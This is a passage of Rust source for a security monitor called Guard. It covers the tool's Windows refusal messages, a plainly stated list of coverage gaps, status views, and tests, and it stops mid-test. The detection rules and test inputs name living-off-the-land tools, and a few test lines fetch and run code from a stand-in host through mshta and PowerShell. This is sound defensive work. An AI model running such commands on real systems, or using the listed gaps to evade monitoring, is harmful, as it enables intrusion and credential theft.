//! `guard` on Windows: what its blocks say, and what `guard coverage` says Guard
//! on Windows does and does not cover.
//!
//! No version of Guard runs on Windows yet, so there is nothing to refuse: this
//! file is the words the policy tables of `policy::win` will be told in, and
//! the coverage block that says plainly what the first version, which runs in
//! user mode only, will not do. That version is a flight recorder and a tripwire
//! for decoy credentials: it records what a session does, tells it after the
//! first act, and stops a whole session that touches a decoy. It refuses only
//! inside a session Guard starts itself, by the access list of the token it
//! gives it. A driver, which Microsoft must sign, is what would refuse for every
//! session, and it is not built. Built and tested on every system.
//!
//! A block is a Windows block by its program's path, a drive or a share, since
//! the macOS and Linux words of every other block stay as they are. Its `event`
//! is the tool's name, as the table of `policy::win::tools` knows it; `detail`
//! is the one that table says ([`policy::win::tools::Judged`]): how the tool was given what it
//! ran, `unread`, `remote`, `inline` or `local`; and `partly` where a handle to a program of
//! Guard's kept the rights that read it ([`policy::win::reach::detail_of`]).

use control::protocol::{Block, Outcome};
use model::{Answer, EventKind, Record, Target, Verdict};
use policy::win::rules;
use windows_client::claim::AuditState;
use windows_client::standing::Standing;

use crate::coverage::{AgentLine, Counts, Note, State, View, row};
use crate::words::{NAME_LEN, clean};

/// What one rule says of what a session tried, and why it was refused.
#[derive(Clone, Copy, Debug)]
pub struct RuleWords {
    pub rule: &'static str,
    /// The title of a refusal.
    pub title: &'static str,
    /// What the session tried, after "tried to".
    pub tried: &'static str,
    /// Why it was refused.
    pub why: &'static str,
}

/// The rules a Windows block cites, each with its words.
pub const WORDS: &[RuleWords] = &[
    RuleWords {
        rule: rules::PROXY_EXECUTION,
        title: "Refused a Session Running Code Through a System Tool",
        tried: "run content through a system tool built for something else",
        why: "code from outside, and code a package runs while it is installed or built, has no reason to run content through this tool",
    },
    RuleWords {
        rule: rules::JOBS,
        title: "Refused a Session Setting Up a Job, a Service or a WMI Object",
        tried: "set up or change a job, a service or a WMI object",
        why: "what it sets up runs later, outside the session",
    },
    RuleWords {
        rule: rules::SYSTEM_SETTINGS,
        title: "Refused a Session Turning Off a Protection of the System",
        tried: "turn off or clear a protection of the system: a log, a backup, an audit setting or the firewall",
        why: "a protection turned off from a session is not there when something else needs it",
    },
    RuleWords {
        rule: rules::CREDENTIAL_STORE,
        title: "Refused a Session Reading the Credentials the System Keeps",
        tried: "list, save or copy the credentials the system keeps",
        why: "no session has a use for them",
    },
    RuleWords {
        rule: rules::ADMINISTRATOR,
        title: "Refused a Session Making an Account or Running as Another User",
        tried: "make or change an account, or run a program as another user",
        why: "a session that becomes another user has left its place",
    },
    RuleWords {
        rule: rules::OTHER_PROCESS,
        title: "Refused a Session Taking the Memory or Control of Another Program",
        tried: "take the memory or control of another program",
        why: "it would let the session run code in a program Guard does not judge",
    },
    RuleWords {
        rule: policy::net::RULE,
        title: "Refused a Session Downloading With a Command Line Tool",
        tried: "download through a command line tool",
        why: "code from outside has no reason to download with this tool",
    },
    RuleWords {
        rule: rules::GUARD_ITSELF,
        title: "Refused a Session Stopping or Changing Guard",
        tried: "stop, suspend or change one of the programs of Guard",
        why: "no session may change Guard",
    },
    RuleWords {
        rule: rules::PLANTING,
        title: "Refused a Session Writing Something That Runs Later",
        tried: "write a file or a registry key that runs code later",
        why: "what it writes runs again when you sign in or start something, outside the session",
    },
    RuleWords {
        rule: rules::SIGN_IN,
        title: "Refused a Session Signing In to This Machine",
        tried: "sign in to this machine through one of its network services",
        why: "a sign-in from a session is a way out of it",
    },
    RuleWords {
        rule: "R-007",
        title: "Refused a Session Using an SSH Agent",
        tried: "connect to an SSH agent",
        why: "an agent signs in as you, and no session has a use for that",
    },
];

/// The rules of the credential files the places' tables name, which the glue cites for a
/// file below a profile: one set of words says each.
pub const CREDENTIAL_RULES: &[&str] = &["R-001", "R-002", "R-003", "R-004", "R-005", "R-006", "R-009", "R-010", "R-011", "R-015", "R-019", "R-032"];

const CREDENTIAL_WORDS: RuleWords = RuleWords {
    rule: "credential",
    title: "Refused a Session Reading a Credential File",
    tried: "open a file that holds a credential",
    why: "no session has a use for it",
};

/// The words of a rule, if it has any.
pub fn words_for(rule: &str) -> Option<&'static RuleWords> {
    WORDS.iter().find(|w| w.rule == rule).or_else(|| CREDENTIAL_RULES.contains(&rule).then_some(&CREDENTIAL_WORDS))
}

/// Whether the block's program is at a Windows path: a drive and a separator, or
/// a share.
pub fn is_windows(b: &Block) -> bool {
    let c: Vec<char> = b.process.chars().take(3).collect();
    matches!(c.as_slice(), [d, ':', '\\' | '/'] if d.is_ascii_alphabetic()) || b.process.starts_with("\\\\")
}

/// The tool's name: the block's event, which the table of tools knows it by,
/// cut to one short line.
fn tool(b: &Block) -> String {
    clean(&b.event.to_lowercase(), NAME_LEN)
}

/// What started the session, in words.
fn started_by(b: &Block) -> String {
    match &b.outer {
        Some(o) => format!("{} run by {}", b.kind.describe(), o.kind.describe()),
        None => b.kind.describe().to_owned(),
    }
}

/// What a block let through and told says: the title, what the session did, and why
/// it was let through. Only the rules that tell have any; the others tell nothing.
fn told_words(rule: &str) -> Option<(&'static str, &'static str, &'static str)> {
    if rule == rules::OTHER_PROCESS {
        Some(("A Session Read Another Program", "read the memory or the token of another program", "A handle cannot be refused that right, so it was let through and recorded; check it if you did not expect it."))
    } else if rule == rules::GUARD_ITSELF {
        Some(("A Session Read a Program of Guard", "read the memory of one of the programs of Guard", "A handle cannot be refused that right, so it was let through and recorded; nothing is built that keeps a session from reading it."))
    } else if rule == policy::net::RULE {
        Some(("A Session Ran a Download", "ran a download through a command line tool", "Agents download as ordinary work, so it was let through, and you are told once for each tool; check it if you did not expect it."))
    } else {
        None
    }
}

/// What a tool of the proxy rule was given, by its block's detail.
fn given(b: &Block) -> &'static str {
    match b.detail.as_deref() {
        Some("unread") => "a command that Guard cannot read",
        Some("remote") => "content it fetched from a URL or another machine",
        Some("inline") => "a script given on its command line",
        _ => "a file on this machine",
    }
}

/// Whether a tool of the proxy rule only fetches: the two that Microsoft built
/// for something else and that fetch a file from a URL.
fn fetches(b: &Block) -> bool {
    matches!(b.event.to_lowercase().as_str(), "certutil" | "bitsadmin") && b.detail.as_deref() == Some("remote")
}

/// The title and the body of a Windows block's notification, if it is one and
/// its rule has words: a refusal says what was tried and why, a block that
/// would have been refused says it was only observed, and a tool told says so.
/// None for every other block, whose words are the other platforms'.
pub fn notification(b: &Block) -> Option<(String, String)> {
    if !is_windows(b) {
        return None;
    }
    let w = words_for(&b.rule)?;
    let name = tool(b);
    let who = if name.is_empty() { format!("A program, started by {},", started_by(b)) } else { format!("{name}, started by {},", started_by(b)) };
    let proxy = b.rule == rules::PROXY_EXECUTION;
    let tried = match (proxy, fetches(b)) {
        (true, true) => "fetch a file from a URL through a system tool built for something else".to_owned(),
        (true, false) => format!("run {} through a system tool built for something else", given(b)),
        _ => w.tried.to_owned(),
    };
    // A handle to a program of Guard's that asked for rights that read it as well loses the rest and keeps these.
    let why = if b.rule == rules::GUARD_ITSELF && b.detail.as_deref() == Some("partly") {
        "no session may change Guard. What stops or changes it was taken from the handle, and the rights that read it stay on it, since a handle callback cannot take them away"
    } else {
        w.why
    };
    match b.outcome {
        Outcome::Denied => Some((w.title.to_owned(), format!("{who} tried to {tried}. It was refused: {why}."))),
        Outcome::WouldDeny if b.detail.as_deref() == Some("hole") => Some((
            "A Session Was Not Held by Its Access List".to_owned(),
            format!("{who} tried to {tried}. Guard started this session and its access list names that place, yet Windows let it through. It was done and recorded; check it if you did not expect it."),
        )),
        Outcome::WouldDeny => Some((w.title.to_owned(), format!("{who} tried to {tried}. Guard on Windows cannot refuse this outside a session it started, so it was let through and recorded."))),
        Outcome::Told if proxy => {
            let did = match fetches(b) {
                true => "fetched a file from a URL".to_owned(),
                false => format!("ran {}", given(b)),
            };
            Some((
                "A Session Ran a System Tool Built for Something Else".to_owned(),
                format!(
                    "{who} {did}. Agents run such tools as ordinary work, so it was let through, and you are told once for each tool; check it if you did not expect it."
                ),
            ))
        }
        Outcome::Told => match told_words(&b.rule) {
            Some((title, did, after)) => Some((title.to_owned(), format!("{who} {did}. {after}"))),
            None => Some(("A Session Was Let Through".to_owned(), format!("{who} tried to {tried}. It was let through, and recorded."))),
        },
        // Windows has no exception and no pause, so these are let through and recorded as any is.
        Outcome::AllowedByException | Outcome::ObservedWhilePaused => Some(("A Session Was Let Through".to_owned(), format!("{who} tried to {tried}. It was let through, and recorded."))),
    }
}

/// What the first version, user mode only, will not cover, said plainly. Each
/// is a limit reasoned out, shown by no run on Windows yet.
pub const GAPS: &[&str] = &[
    "The credential store: Credential Manager and DPAPI are answered by services of the system, so a read of them is not a read of a file or a key that Guard sees. Not covered.",
    "DPAPI: the keys that protect what a program stores for the account are used inside the system, and nothing Guard sees says who asked. Not covered.",
    "Window messages: a session can send messages to the windows you have open. Not covered, unless Guard starts the session on a desktop of its own.",
    "WSL 2: what runs inside a Linux distribution is in another kernel, and Guard on Windows does not reach inside it. A session starting WSL is not judged yet.",
    "Reading the memory of another program: the rights a handle callback may take away, by the list Microsoft gives, do not include the right to read, so a read is told and nothing can stop it, driver or not.",
    "A Dev Drive: places on a Dev Drive are not judged yet.",
    "A session that runs as an administrator: it can stop Guard, so the claim ends there.",
    "A session Guard did not start: before a driver exists, nothing is stopped for it. It is recorded and told after its first act, and a decoy it touches stops the whole session.",
    "PowerShell given its command encoded, on standard input or as a script file, however the script is run, is judged as a line that was cut: told to an agent, and for any other session one the rule would stop once a driver exists, which none does yet. That would stop the run of a script file by an install script, a cost kept until a measured version decides. A line it can read is read as the host and the language read it and judged by the commands it names: a name built from a variable, a format string or a call through .NET or COM, or a pattern given to Get-Command by its verb and noun, is not seen.",
    "A system tool run through another program: dotnet msbuild has not the image of MSBuild and the curl of Git for Windows is not the curl of the system, so neither is judged as the tool it is. A tool that opens a prompt reads the commands that follow from standard input: the bare ones, and netsh given a firewall context alone, are judged as lines that were cut, and the prompt of any other context is not.",
    "npm told by a project to run its scripts in another shell: the shell it starts is not cmd.exe, and what it starts is in no session. Whether that setting reaches install scripts is unverified.",
    "Process enumerators: tasklist, wmic process and Get-Process read many programs, each a told read. The analyser is to fold such a burst, which is its batch, not built here.",
    "A program that WMI, COM or the service manager starts for a caller: it is not a child of the caller, so it is in no session unless the process that asked is named as its parent.",
    "Events lost while the observer is overrun: a loss is counted and told, and what came before it may be lost.",
];

/// What `guard coverage` says on Windows where nothing runs: no row is in force, and
/// each says what the first version will do and what it will not. It is the view of
/// an observer that is not running ([`coverage_view_for`]).
pub fn coverage_view() -> View {
    coverage_view_for(&Standing::not_running())
}

fn not_running_view() -> View {
    let off = |what: &str| (State::Off, format!("Not built: {what}"));
    let none = || (State::None, "-".to_owned());
    let rows = vec![
        row("credential files", "R-001", None, off("held in a session Guard starts, told for others"), none()),
        row("credential store", rules::CREDENTIAL_STORE, None, (State::Off, "Not covered: the system answers the read".to_owned()), none()),
        row("startup places and keys", policy::persist::RULE, None, off("told after the first act"), none()),
        row("jobs, services, WMI", rules::JOBS, None, off("told after the first act"), none()),
        row("system tools", rules::PROXY_EXECUTION, None, off("told after the first act"), none()),
        row("protections", rules::SYSTEM_SETTINGS, None, off("told after the first act"), none()),
        row("accounts, elevation", rules::ADMINISTRATOR, None, off("told after the first act"), none()),
        row("other programs", rules::OTHER_PROCESS, None, off("held only by a driver"), none()),
        row("decoy credentials", policy::canary::RULE, None, off("told, and the session stopped"), none()),
        row("Guard itself", rules::GUARD_ITSELF, None, off("nothing protects it yet; a driver would"), none()),
    ];
    View {
        running: false,
        headline: "Guard is NOT built for Windows: nothing runs, so nothing below is in force. This is what its first version, user mode only, will and will not cover.".to_owned(),
        rows,
        explain: "A version of Guard that runs in user mode only is a flight recorder and a tripwire for decoy credentials. It records what a session does, tells you after the first act, and \
                  stops the whole session that touches a decoy. It refuses only inside a session Guard starts itself, by the access list of the token it gives the session. For every other \
                  session it refuses nothing: that needs a driver, which Microsoft must sign and which is not built. Each row says what is planned; none has been run on Windows."
            .to_owned(),
        agents: vec![
            AgentLine { recognised: None, text: "Claude Code, by its publisher and file name, and the shell npm runs a package script in: planned, not run on Windows".to_owned() },
            AgentLine { recognised: None, text: "Install and build scripts of the other package managers: not known yet".to_owned() },
        ],
        notes: vec![Note { ok: Some(false), text: "No version of Guard runs on Windows yet.".to_owned() }],
        gaps: GAPS.iter().map(|g| (*g).to_owned()).collect(),
        counts: Counts { enforced: 0, gaps: GAPS.len() },
        health: Vec::new(),
        listening: "Not listed: Guard has no version for Windows yet.".to_owned(),
    }
}

/// The phrase every text that says a refusal was made carries.
pub const WHERE_IT_REFUSES: &str = "in sessions Guard starts";

/// What `guard status` says of the observer on Windows, a plain line each. Nothing is
/// said to be refused, held or stopped unless a session Guard started was read back and
/// holds, and then only of sessions Guard starts.
pub fn status_lines(s: &Standing) -> Vec<String> {
    if !s.running {
        return vec!["Guard is not running on Windows: nothing is recorded or told.".to_owned()];
    }
    let mut out = vec!["Guard on Windows records what a session does and tells you after each act, for every session wherever it came from. It cannot stop anything in a session it did not start.".to_owned()];
    if s.refuses > 0 {
        out.push(format!("In sessions Guard starts, Windows itself refuses what their access list names, while Guard can vouch for them: {} such sessions now.", s.refuses));
    } else if s.launched > 0 {
        out.push(format!("{} sessions Guard started are told only: what was read back of them does not hold, or Guard cannot vouch for them now.", s.launched));
    }
    if s.refused > 0 {
        out.push(format!("Windows refused {} acts {WHERE_IT_REFUSES}.", s.refused));
    }
    if s.told > 0 {
        out.push(format!("{} acts told so far, {} of them holes: the place is one a session access list names, and the act was done anyway.", s.told, s.holes));
    }
    if s.blind {
        out.push(if s.lost_events > 0 {
            format!("{} events were lost. Guard cannot vouch for what it did not see until it has read events again.", s.lost_events)
        } else {
            "Guard cannot vouch for what it sees now: a table is full, the sensor has ended or the audit policy is off.".to_owned()
        });
    }
    match s.audit {
        AuditState::On => {}
        AuditState::Off => out.push("The audit policy reads back off: Guard sees almost nothing until it is on.".to_owned()),
        AuditState::Unreadable => out.push("The audit policy could not be read, so Guard cannot say what it sees.".to_owned()),
    }
    if s.elevated > 0 {
        out.push(format!("{} sessions have a token of High or System integrity: Guard cannot vouch for them.", s.elevated));
    }
    if s.unjudged > 0 {
        out.push(format!("{} services or tasks have no key in the tables: they are told as made, and not judged.", s.unjudged));
    }
    if s.doubt > 0 {
        out.push(format!("{} things were judged on less than was wanted: a program that could not be read, a start with no known creator, a session with no facts, or a machine that could not be read.", s.doubt));
    }
    if s.records_lost > 0 {
        out.push(format!("{} records could not be written.", s.records_lost));
    }
    if s.overflowed > 0 {
        out.push(format!("{} processes could not be tracked, for want of room.", s.overflowed));
    }
    out
}

/// What the rows of `guard coverage` are of: a place a session's access list can name,
/// which Windows itself can refuse in a session Guard started; something only told; or
/// something not built.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Kind {
    Refusable,
    Told,
    NotBuilt,
}

/// What `guard coverage` says on Windows for the observer as it stands. Where none runs
/// it is [`coverage_view`]. Where one does, no row says it is held unless sessions Guard
/// started were read back and hold, and then the row says it only of those.
pub fn coverage_view_for(s: &Standing) -> View {
    if !s.running {
        return not_running_view();
    }
    let seeing = match s.audit {
        AuditState::Off => Some((State::Off, "Off: the audit policy is off, so nothing is seen".to_owned())),
        AuditState::Unreadable => Some((State::Unknown, "Not known: the audit policy could not be read".to_owned())),
        AuditState::On if s.blind => Some((State::Unknown, "Cannot vouch: events were lost, a table is full or the sensor has stopped".to_owned())),
        AuditState::On => None,
    };
    let told = || seeing.clone().unwrap_or_else(|| (State::Observe, "Told after the first act".to_owned()));
    let by = |kind: Kind, off: &str| match (kind, &seeing) {
        (Kind::NotBuilt, _) => (State::Off, format!("Not built: {off}")),
        (Kind::Refusable, None) if s.refuses > 0 => (State::Enforced, format!("Refused {WHERE_IT_REFUSES} ({} now), by Windows itself; told for every other session", s.refuses)),
        _ => told(),
    };
    let none = || (State::None, "-".to_owned());
    let rows = vec![
        row("credential files", "R-001", None, by(Kind::Refusable, ""), none()),
        row("credential store", rules::CREDENTIAL_STORE, None, (State::Off, "Not covered: the system answers the read".to_owned()), none()),
        row("startup places and keys", policy::persist::RULE, None, by(Kind::Refusable, ""), none()),
        row("jobs, services, WMI", rules::JOBS, None, by(Kind::Refusable, ""), none()),
        row("system tools", rules::PROXY_EXECUTION, None, by(Kind::Told, ""), none()),
        row("protections", rules::SYSTEM_SETTINGS, None, by(Kind::Told, ""), none()),
        row("accounts, elevation", rules::ADMINISTRATOR, None, by(Kind::Told, ""), none()),
        row("other programs", rules::OTHER_PROCESS, None, by(Kind::Told, ""), none()),
        row("decoy credentials", policy::canary::RULE, None, by(Kind::NotBuilt, "told, and the session stopped"), none()),
        row("Guard itself", rules::GUARD_ITSELF, None, by(Kind::NotBuilt, "nothing protects it yet; a driver would"), none()),
    ];
    let enforced = rows.iter().filter(|r| r.read_state == State::Enforced).count();
    let headline = if enforced > 0 {
        format!("Guard on Windows runs in user mode. It records and tells for every session, and {WHERE_IT_REFUSES} Windows itself refuses what their access list names.")
    } else {
        "Guard on Windows runs in user mode. It records and tells for every session, and holds none of them: no session it started has an access list that was read back and holds.".to_owned()
    };
    View {
        running: true,
        headline,
        rows,
        explain: "A version of Guard that runs in user mode only is a flight recorder and a tripwire for decoy credentials. It records what a session does and tells you after the first act, \
                  for every session wherever it came from. It cannot stop anything in a session it did not start: that needs a driver, which Microsoft must sign and which is not built. \
                  Where Guard started the session, the access check of Windows holds it to the token and the job Guard gave it, which Guard reads back; where that cannot be read, or does not hold, the row says told."
            .to_owned(),
        agents: vec![
            AgentLine { recognised: None, text: "Claude Code, by its publisher and file name, and the shell npm runs a package script in: built and host-tested, not run on Windows".to_owned() },
            AgentLine { recognised: None, text: "Install and build scripts of the other package managers: not known yet".to_owned() },
        ],
        notes: vec![
            Note { ok: Some(!s.blind), text: if s.blind { "Guard cannot vouch for what it did not see.".to_owned() } else { "Nothing seen was lost.".to_owned() } },
            Note { ok: Some(s.audit == AuditState::On), text: format!("The audit policy reads back {}.", match s.audit { AuditState::On => "on", AuditState::Off => "off", AuditState::Unreadable => "unread" }) },
        ],
        gaps: GAPS.iter().map(|g| (*g).to_owned()).collect(),
        counts: Counts { enforced, gaps: GAPS.len() },
        health: Vec::new(),
        listening: "Not listed: Guard does not list listeners on Windows.".to_owned(),
    }
}

/// The text inside a record, cut to what a block holds.
fn text(s: &str) -> String {
    let mut end = s.len().min(1_024);
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    s[..end].to_owned()
}

/// What an `args` entry of a Windows record says, as `NAME=VALUE`.
fn arg<'a>(rec: &'a Record, name: &str) -> Option<&'a str> {
    rec.args.iter().find_map(|a| a.strip_prefix(name)?.strip_prefix('='))
}

/// The block a record of the Windows observer describes, if it describes one: an act a
/// session did that was told, or that Windows itself refused in a session Guard started.
/// `seq` is left 0 for the feed to number.
pub fn block_of(rec: &Record, unix_ms: u64) -> Option<Block> {
    let agent = rec.agent.as_ref()?;
    let rule = rec.rule.as_deref()?;
    let windows_run = rec.event == EventKind::NotifyExec && matches!(rec.target, Target::Process(_)) && rule_is_windows_run(rec);
    if !rec.event.is_windows() && !windows_run {
        return None;
    }
    let outcome = match (rec.sent, rec.would) {
        (Answer::Deny, _) => Outcome::Denied,
        (Answer::Allow, Verdict::Deny) => Outcome::WouldDeny,
        (Answer::Allow, Verdict::Log) => Outcome::Told,
        (Answer::Allow, Verdict::Allow) => return None,
    };
    let (kind_word, file) = match &rec.target {
        Target::File { path, .. } => ("file", path.clone()),
        Target::WinRegistry { key, .. } => ("registry", key.clone()),
        Target::WinService { name, .. } => ("service", name.clone()),
        Target::Socket { path, .. } => (if rec.event == EventKind::NotifyWinPipe { "pipe" } else { "connect" }, path.clone()),
        Target::Signal { process, .. } => ("handle", process.path.clone()),
        Target::Process(p) => ("run", p.path.clone()),
        Target::Move { .. } | Target::Login { .. } | Target::Service { .. } | Target::LaunchItem { .. } | Target::GuardChange { .. } => return None,
    };
    let hole = rec.args.iter().any(|a| a == "hole");
    let detail = if hole { Some("hole".to_owned()) } else { arg(rec, "detail").map(text) };
    let process = if rec.actor.path.is_empty() { r"\\?\unknown".to_owned() } else { text(&rec.actor.path) };
    Some(Block {
        canary: None,
        seq: 0,
        ts: rec.ts.clone(),
        unix_ms,
        event: arg(rec, "event").map_or_else(|| kind_word.to_owned(), text),
        outcome,
        rule: text(rule),
        what: words_for(rule).map_or("a place Guard watches", |w| w.tried).to_owned(),
        credential: if rule == rules::GUARD_ITSELF { "guard" } else { "unknown" }.to_owned(),
        tier: 0,
        file: text(&file),
        alias_of: None,
        device: None,
        inode: None,
        process,
        pid: rec.actor.pid,
        auid: 0,
        euid: 0,
        signing_id: None,
        team_id: None,
        platform: false,
        cdhash: None,
        cs_flags: None,
        session: agent.session.clone(),
        kind: agent.kind,
        root_actor: false,
        detail,
        outer: agent.outer.clone(),
        tripwire: None,
        analyser: None,
    })
}

/// Whether a record of an exec is the Windows observer's: the observer's own are the
/// ones that carry `event=` in their arguments, which no other writer's do.
fn rule_is_windows_run(rec: &Record) -> bool {
    arg(rec, "event").is_some()
}

#[cfg(test)]
mod tests {
    use super::*;
    use model::AgentKind;

    fn block(rule: &str, outcome: Outcome, event: &str, detail: Option<&str>, kind: AgentKind) -> Block {
        Block {
            rule: rule.into(),
            outcome,
            event: event.into(),
            detail: detail.map(str::to_owned),
            kind,
            process: format!(r"C:\Windows\System32\{event}.exe"),
            file: String::new(),
            ..crate::words::tests::block()
        }
    }

    /// The rules a Windows decision cites, each with the words of a refusal.
    const CITED: [&str; 11] =
        [rules::PROXY_EXECUTION, rules::JOBS, rules::SYSTEM_SETTINGS, rules::CREDENTIAL_STORE, rules::ADMINISTRATOR, rules::OTHER_PROCESS, rules::GUARD_ITSELF, policy::net::RULE, rules::PLANTING, rules::SIGN_IN, "R-007"];

    fn plain(s: &str) -> bool {
        !s.contains("  ") && !s.contains('\n') && !s.contains(['\u{2013}', '\u{2014}']) && !s.trim().is_empty() && s.trim() == s
    }

    /// What Guard writes itself, which reaches logs that are safe to read on
    /// Linux: ASCII, and no apostrophe.
    fn own(s: &str) -> bool {
        plain(s) && s.is_ascii() && !s.contains('\'')
    }

    /// Each rule a Windows decision cites has a title and a body, for a refusal,
    /// and for one only observed.
    #[test]
    fn every_rule_has_a_title_and_a_body() {
        assert_eq!(WORDS.len(), CITED.len());
        for rule in CITED {
            assert!(words_for(rule).is_some(), "{rule}");
            for outcome in [Outcome::Denied, Outcome::WouldDeny, Outcome::Told, Outcome::AllowedByException, Outcome::ObservedWhilePaused] {
                for kind in [AgentKind::ClaudeCode, AgentKind::InstallScript, AgentKind::Remote] {
                    let b = block(rule, outcome, "tool", Some("local"), kind);
                    let (title, body) = notification(&b).unwrap_or_else(|| panic!("{rule} {outcome:?} has no words"));
                    assert!(title.len() > 15 && !title.ends_with('.'), "{title}");
                    assert!(body.ends_with('.') && body.contains("tool, started by"), "{body}");
                    match outcome {
                        Outcome::Denied => assert!(body.contains("It was refused:") && title.starts_with("Refused"), "{title}: {body}"),
                        Outcome::WouldDeny => assert!(body.contains("cannot refuse this outside a session it started") && !body.contains("only observing") && title.starts_with("Refused"), "{title}: {body}"),
                        _ => assert!(body.contains("let through"), "{title}: {body}"),
                    }
                }
            }
        }
        let mut rules_seen: Vec<&str> = WORDS.iter().map(|w| w.rule).collect();
        rules_seen.sort_unstable();
        rules_seen.dedup();
        assert_eq!(rules_seen.len(), WORDS.len(), "a rule twice");
    }

    /// The words are plain: ASCII, one line, no double space, no apostrophe in the
    /// strings that reach logs that are safe to read on Linux, and no dash.
    #[test]
    fn the_words_are_plain() {
        let mut n = 0;
        for w in WORDS {
            for s in [w.title, w.tried, w.why] {
                assert!(own(s), "{s}");
            }
            assert!(w.title.split(' ').filter(|x| x.len() > 3).all(|x| x.chars().next().is_some_and(char::is_uppercase)), "a title is in title case: {}", w.title);
        }
        for rule in CITED {
            for detail in [Some("remote"), Some("inline"), Some("local"), None] {
                for outcome in [Outcome::Denied, Outcome::WouldDeny, Outcome::Told] {
                    for event in ["mshta", "certutil", "bitsadmin"] {
                        let b = block(rule, outcome, event, detail, AgentKind::InstallScript);
                        if let Some((t, body)) = notification(&b) {
                            n += 1;
                            assert!(plain(&t) && plain(&body), "{t}: {body}");
                        }
                    }
                }
            }
        }
        for g in GAPS {
            assert!(own(g) && g.ends_with('.'), "{g}");
        }
        assert!(n > 60, "{n}");
    }

    /// A refusal of a package's tool, and a tell of an agent's, in their words.
    #[test]
    fn a_refusal_and_a_tell_are_said_in_their_words() {
        let b = block(rules::PROXY_EXECUTION, Outcome::Denied, "mshta", Some("remote"), AgentKind::InstallScript);
        let (title, body) = notification(&b).unwrap();
        assert_eq!(title, "Refused a Session Running Code Through a System Tool");
        assert_eq!(
            body,
            "mshta, started by a package's install script, tried to run content it fetched from a URL or another machine through a system tool built for something else. \
             It was refused: code from outside, and code a package runs while it is installed or built, has no reason to run content through this tool."
        );
        let b = block(rules::PROXY_EXECUTION, Outcome::Told, "regsvr32", Some("local"), AgentKind::ClaudeCode);
        let (title, body) = notification(&b).unwrap();
        assert_eq!(title, "A Session Ran a System Tool Built for Something Else");
        assert!(body.starts_with("regsvr32, started by Claude Code, ran a file on this machine.") && body.contains("you are told once for each tool"), "{body}");
        let b = block(rules::PROXY_EXECUTION, Outcome::Denied, "certutil", Some("remote"), AgentKind::Remote);
        assert!(notification(&b).unwrap().1.contains("tried to fetch a file from a URL"), "{b:?}");
        // A rule that is only ever refused says a block let through is let through, not told.
        let (title, body) = notification(&block(rules::JOBS, Outcome::Told, "schtasks", None, AgentKind::ClaudeCode)).unwrap();
        assert_eq!(title, "A Session Was Let Through");
        assert!(body.ends_with("It was let through, and recorded."), "{body}");
        // A read the callback cannot take away, and a download, each have words of their own.
        let (title, body) = notification(&block(rules::OTHER_PROCESS, Outcome::Told, "handle", None, AgentKind::ClaudeCode)).unwrap();
        assert_eq!(title, "A Session Read Another Program");
        assert!(body.contains("A handle cannot be refused that right"), "{body}");
        let (title, body) = notification(&block(policy::net::RULE, Outcome::Told, "curl", Some("remote"), AgentKind::ClaudeCode)).unwrap();
        assert_eq!(title, "A Session Ran a Download");
        assert!(body.starts_with("curl, started by Claude Code, ran a download through a command line tool."), "{body}");
    }

    /// A block that is not a Windows block, and one with no words for its rule,
    /// are left to the words of the other platforms.
    #[test]
    fn only_a_windows_block_with_words_is_said_here() {
        for rule in CITED.iter().copied().chain(["R-001", "R-013", "R-030"]) {
            let mut b = block(rule, Outcome::Denied, "tool", None, AgentKind::ClaudeCode);
            b.process = "/usr/bin/python3".into();
            assert_eq!(notification(&b), None, "{rule} on another platform");
        }
        for rule in ["R-030", "R-099"] {
            assert_eq!(notification(&block(rule, Outcome::Denied, "tool", None, AgentKind::ClaudeCode)), None, "{rule} has no Windows words");
        }
        for p in [r"C:\x\a.exe", "c:/x/a.exe", r"\\server\share\a.exe", r"Z:\a"] {
            let mut b = block(rules::JOBS, Outcome::Denied, "schtasks", None, AgentKind::ClaudeCode);
            b.process = p.into();
            assert!(is_windows(&b) && notification(&b).is_some(), "{p}");
        }
        for p in ["/Users/e2/a", "a.exe", "C:a.exe", "", r"\a\b"] {
            let mut b = block(rules::JOBS, Outcome::Denied, "schtasks", None, AgentKind::ClaudeCode);
            b.process = p.into();
            assert!(!is_windows(&b), "{p}");
        }
    }

    /// No outcome of any rule, for any tool name and any way the tool was given what it ran,
    /// leaves an empty slot in what is said: nothing before a full stop or a comma that
    /// names nothing, and a block with no tool name says a program.
    #[test]
    fn no_outcome_leaves_an_empty_slot() {
        let mut n = 0;
        for rule in CITED {
            for outcome in [Outcome::Denied, Outcome::WouldDeny, Outcome::Told, Outcome::AllowedByException, Outcome::ObservedWhilePaused] {
                for event in ["", "mshta", "certutil", "handle", "\u{200b}"] {
                    for detail in [None, Some("remote"), Some("inline"), Some("local"), Some("unread"), Some("")] {
                        for kind in [AgentKind::ClaudeCode, AgentKind::InstallScript, AgentKind::Exposed] {
                            let b = block(rule, outcome, event, detail, kind);
                            let (title, body) = notification(&b).unwrap_or_else(|| panic!("{rule} {outcome:?} {event:?}"));
                            n += 1;
                            for s in [&title, &body] {
                                assert!(plain(s) && !s.contains(" .") && !s.contains(" ,") && !s.contains(",,") && !s.contains("to .") && !s.contains(['{', '}']) && !s.starts_with(','), "{s:?}");
                            }
                            assert!(body.ends_with('.') && body.len() > 40, "{body:?}");
                            if event.is_empty() {
                                assert!(body.starts_with("A program, started by"), "{body}");
                            }
                        }
                    }
                }
            }
        }
        assert!(n > 2000, "{n}");
    }

    fn tag(kind: AgentKind) -> model::AgentTag {
        model::AgentTag { kind, session: "400.1".into(), root_token: model::ProcessToken::for_test(400, 1), outer: None }
    }

    /// A block as an observer makes it from a decision: the rule it cites, its outcome, and the detail
    /// the table that made it gives.
    fn from_decision(d: &policy::Decision, event: &str, detail: Option<&str>, kind: AgentKind) -> Block {
        let outcome = match d.would {
            model::Verdict::Deny => Outcome::Denied,
            _ => Outcome::Told,
        };
        block(d.rule.expect("a decision that is no allowance names a rule"), outcome, event, detail, kind)
    }

    /// The words of every decision the tables make, each from the detail the table itself gives, and
    /// not one made up: a command Guard cannot read is said so, a share and a URL are said, and
    /// no decision of any tool, for a session of any level, has an empty slot.
    #[test]
    fn every_decision_the_tables_make_is_said_from_their_own_detail() {
        use policy::win::cmdline::Line;
        use policy::win::tools::judge_with;
        let lines = [
            ("mshta", r"mshta c:\x\a.hta"),
            ("mshta", "mshta http://h/a.hta"),
            ("mshta", "mshta vbscript:x"),
            ("powershell", "powershell -EncodedCommand SQBlAFgA"),
            ("powershell", "powershell -c Stop-Service x"),
            ("powershell", "powershell -c iwr http://h/a"),
            ("powershell", r"powershell C:\x\evil.ps1"),
